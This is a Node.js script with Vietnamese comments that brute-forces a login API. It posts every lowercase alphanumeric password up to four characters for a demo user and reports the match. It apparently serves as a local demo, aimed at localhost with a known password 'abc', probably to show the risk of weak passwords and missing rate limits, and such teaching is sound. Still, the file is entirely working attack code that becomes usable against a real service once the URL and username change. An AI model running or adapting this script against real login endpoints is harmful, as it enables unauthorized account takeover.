const axios = require('axios');

const TARGET_URL = 'http://localhost:3001/api/login';
const TARGET_USER = 'demo_user'; // User demo với mật khẩu 'abc'
const CHARS = 'abcdefghijklmnopqrstuvwxyz0123456789'; // Tập ký tự thử nghiệm

async function bruteForce(maxLength) {
  console.log(`🚀 Bắt đầu dò mật khẩu cho user: ${TARGET_USER}`);
  console.log(`🔹 Giới hạn độ dài: ${maxLength} ký tự`);
  console.log(`🔹 Ước tính số tổ hợp (nếu là 4 ký tự): ${Math.pow(CHARS.length, 4).toLocaleString()}`);
  console.log('--------------------------------------------');

  const startTime = Date.now();
  let attempts = 0;

  // Hàm đệ quy tạo tổ hợp
  async function generateAndCheck(currentPrefix, length) {
    if (length === 0) {
      attempts++;
      const password = currentPrefix;

      // Log mỗi 50 lần thử để theo dõi tiến độ
      if (attempts % 50 === 0) {
        console.log(`[${attempts}] Đang thử: ${password}...`);
      }

      try {
        const response = await axios.post(TARGET_URL, {
          username: TARGET_USER,
          password: password
        });

        if (response.status === 200) {
          const duration = (Date.now() - startTime) / 1000;
          console.log('\n✅ THÀNH CÔNG!');
          console.log(`🔑 Mật khẩu tìm thấy: ${password}`);
          console.log(`⏱️ Thời gian: ${duration} giây`);
          console.log(`🔢 Tổng số lần thử: ${attempts}`);
          return true;
        }
      } catch (error) {
        // Đăng nhập thất bại (401) hoặc lỗi khác
        return false;
      }
      return false;
    }

    for (let i = 0; i < CHARS.length; i++) {
      const found = await generateAndCheck(currentPrefix + CHARS[i], length - 1);
      if (found) return true;
    }
    return false;
  }

  // Thử từ độ dài 1 đến maxLength
  for (let len = 1; len <= maxLength; len++) {
    console.log(`\n⏳ Đang thử độ dài ${len}...`);
    const found = await generateAndCheck('', len);
    if (found) return;
  }

  console.log('\n❌ Không tìm thấy mật khẩu trong phạm vi đã thử.');
}

// Chạy demo
bruteForce(4);
